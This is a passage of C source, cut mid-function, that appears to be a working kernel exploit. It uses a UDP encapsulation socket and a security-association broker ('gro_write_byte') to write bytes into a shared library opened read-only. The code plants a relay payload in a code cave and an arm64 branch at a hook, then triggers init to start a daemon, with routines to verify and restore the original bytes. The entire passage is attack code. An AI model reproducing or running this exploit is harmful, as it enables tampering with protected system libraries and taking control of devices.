        free(payload);
        return -1;
    }
    off_t cave_off = 0;
    uint64_t cave_va = 0;
    size_t cave_size = 0;
    if (find_cave(fd, st->hook_off, payload_len, ps,
                  &cave_off, &cave_va, &cave_size) < 0) {
        dc_warn("no suitable cold cave in %s for %zu-byte relay",
                st->libbase, payload_len);
        close(fd);
        free(payload);
        return -1;
    }
    dc_vlog("hook off=0x%lx va=0x%llx cave off=0x%lx va=0x%llx payload=%zu",
            (long)st->hook_off, (unsigned long long)st->hook_va,
            (long)cave_off, (unsigned long long)cave_va, payload_len);

    size_t hook_len = (size_t)(ps - (st->hook_off & (off_t)(ps - 1)));
    size_t cave_len = (size_t)(ps - (cave_off & (off_t)(ps - 1)));
    uint8_t *hook_orig = malloc(hook_len);
    uint8_t *cave_orig = malloc(cave_len);
    if (!hook_orig || !cave_orig ||
        pread(fd, hook_orig, hook_len, st->hook_off) != (ssize_t)hook_len ||
        pread(fd, cave_orig, cave_len, cave_off) != (ssize_t)cave_len) {
        dc_warn("cannot capture original page tails");
        free(hook_orig); free(cave_orig); close(fd); free(payload);
        return -1;
    }
    uint8_t *blob = make_snapshot(st->libbase, st->hook_off, hook_orig, hook_len,
                                  cave_off, cave_orig, cave_len, snap_len);
    if (!blob) {
        dc_warn("out of memory building snapshot");
        free(hook_orig); free(cave_orig); close(fd); free(payload);
        return -1;
    }

    sa_broker_t sa;
    if (sa_start(&sa) < 0) {
        free(blob); free(hook_orig); free(cave_orig); close(fd); free(payload);
        return -1;
    }
    g_writer_spi = sa.spi;
    int sock = create_writer_socket(sa.encap_port, sa.sender_port);
    if (sock < 0) {
        dc_warn("cannot open UDP writer socket: %s", strerror(errno));
        sa_stop(&sa);
        free(blob); free(hook_orig); free(cave_orig); close(fd); free(payload);
        return -1;
    }

    uint32_t seq = 1;
    int fails = 0;
    for (size_t i = 0; i < payload_len && fails <= 8; i++) {
        if (gro_write_byte(fd, sock, cave_off + (off_t)i, payload[i], ++seq, ps) < 0)
            fails++;
        usleep(GRO_DELAY_US);
    }
    for (size_t i = payload_len; i < cave_len && fails <= 8; i++) {
        if (gro_write_byte(fd, sock, cave_off + (off_t)i, cave_orig[i], ++seq, ps) < 0)
            fails++;
        usleep(GRO_DELAY_US);
    }
    usleep(200000);

    uint8_t *exp_cave = malloc(cave_len);
    int cave_ok = 0;
    if (exp_cave) {
        memcpy(exp_cave, cave_orig, cave_len);
        memcpy(exp_cave, payload, payload_len);
        cave_ok = verify_tail(fd, cave_off, exp_cave, cave_len) == 0;
    }
    free(exp_cave);
    if (!cave_ok) {
        dc_warn("relay cave write failed (failures=%d); restoring cave page", fails);
        uint32_t rseq = seq + 100;
        restore_tail(fd, sock, cave_off, cave_orig, cave_len, &rseq, ps);
        usleep(150000);
        int clean = verify_tail(fd, cave_off, cave_orig, cave_len) == 0;
        if (clean)
            dc_warn("cave restored; hook entry untouched, safe to retry");
        else
            dc_warn("cave restore verification failed; reboot before retrying");
        close(sock);
        sa_stop(&sa);
        free(blob);
        free(hook_orig); free(cave_orig);
        close(fd);
        free(payload);
        return -1;
    }

    uint32_t branch = encode_arm64_b((int32_t)((int64_t)cave_va - (int64_t)st->hook_va));
    uint8_t b[4];
    memcpy(b, &branch, 4);
    for (int i = 0; i < 4; i++) {
        if (gro_write_byte(fd, sock, st->hook_off + i, b[i], ++seq, ps) < 0) fails++;
        usleep(GRO_DELAY_US);
    }
    for (size_t i = 4; i < hook_len && fails <= 8; i++) {
        if (gro_write_byte(fd, sock, st->hook_off + (off_t)i, hook_orig[i], ++seq, ps) < 0)
            fails++;
        usleep(GRO_DELAY_US);
    }
    usleep(200000);
    dc_vlog("install writes done, failures=%d branch=0x%08x", fails, branch);

    uint8_t *exp_hook = malloc(hook_len);
    uint8_t *exp_cave2 = malloc(cave_len);
    int ok = 0;
    if (exp_hook && exp_cave2) {
        memcpy(exp_hook, hook_orig, hook_len);
        memcpy(exp_hook, b, 4);
        memcpy(exp_cave2, cave_orig, cave_len);
        memcpy(exp_cave2, payload, payload_len);
        ok = verify_tail(fd, st->hook_off, exp_hook, hook_len) == 0 &&
             verify_tail(fd, cave_off, exp_cave2, cave_len) == 0;
    }
    free(exp_hook);
    free(exp_cave2);

    if (!ok) {
        dc_warn("install verification failed; attempting immediate restore");
        uint32_t rseq = seq + 100;
        restore_tail(fd, sock, st->hook_off, hook_orig, hook_len, &rseq, ps);
        restore_tail(fd, sock, cave_off, cave_orig, cave_len, &rseq, ps);
        usleep(150000);
        int clean = verify_tail(fd, st->hook_off, hook_orig, hook_len) == 0 &&
                    verify_tail(fd, cave_off, cave_orig, cave_len) == 0;
        if (clean)
            dc_warn("original bytes restored; safe to retry");
        else
            dc_warn("restore verification failed; reboot before retrying");
        close(sock);
        sa_stop(&sa);
        free(blob);
        free(hook_orig); free(cave_orig);
        close(fd);
        free(payload);
        return -1;
    }

    close(sock);
    sa_stop(&sa);
    free(hook_orig);
    free(cave_orig);
    close(fd);
    free(payload);

    dc_vlog("patch installed; triggering init reap");
    if (dc_trigger_init_reap() < 0) {
        dc_warn("fork failed while triggering init");
        free(blob);
        return -1;
    }
    if (dc_wait_daemon(port, 20000) < 0) {
        dc_warn("patch is live but daemon did not start; retry or reboot");
        free(blob);
        return -1;
    }
    *snap_blob = blob;
    return 0;
}

int dc_restore_patch(const dc_state_t *st, const uint8_t *snap_blob,
                     size_t snap_len) {
    const uint8_t *hook_orig = NULL, *cave_orig = NULL;
    size_t hook_len = 0, cave_len = 0;
    if (parse_snapshot(st, snap_blob, snap_len,
                       &hook_orig, &hook_len, &cave_orig, &cave_len) < 0) {
        dc_warn("restore snapshot does not match the current patch");
        return -1;
    }
    long ps = sysconf(_SC_PAGESIZE);
    if (ps <= 0) ps = 4096;

    int fd = open(st->libbase, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        dc_warn("open %s: %s", st->libbase, strerror(errno));
        return -1;
    }
    sa_broker_t sa;
    if (sa_start(&sa) < 0) {
        close(fd);
        return -1;
    }
    g_writer_spi = sa.spi;
    int sock = create_writer_socket(sa.encap_port, sa.sender_port);
    if (sock < 0) {
        dc_warn("cannot open UDP writer socket: %s", strerror(errno));
        sa_stop(&sa);
        close(fd);
        return -1;
    }

    uint32_t seq = 1;
    restore_tail(fd, sock, st->hook_off, hook_orig, hook_len, &seq, ps);
    restore_tail(fd, sock, st->cave_off, cave_orig, cave_len, &seq, ps);
    usleep(150000);
    int clean = verify_tail(fd, st->hook_off, hook_orig, hook_len) == 0 &&
                verify_tail(fd, st->cave_off, cave_orig, cave_len) == 0;

    close(sock);
    sa_stop(&sa);
    close(fd);
    if (!clean) {
        dc_warn("restore verification failed; daemon kept alive, reboot required");
        return -1;
    }
    return 0;
}
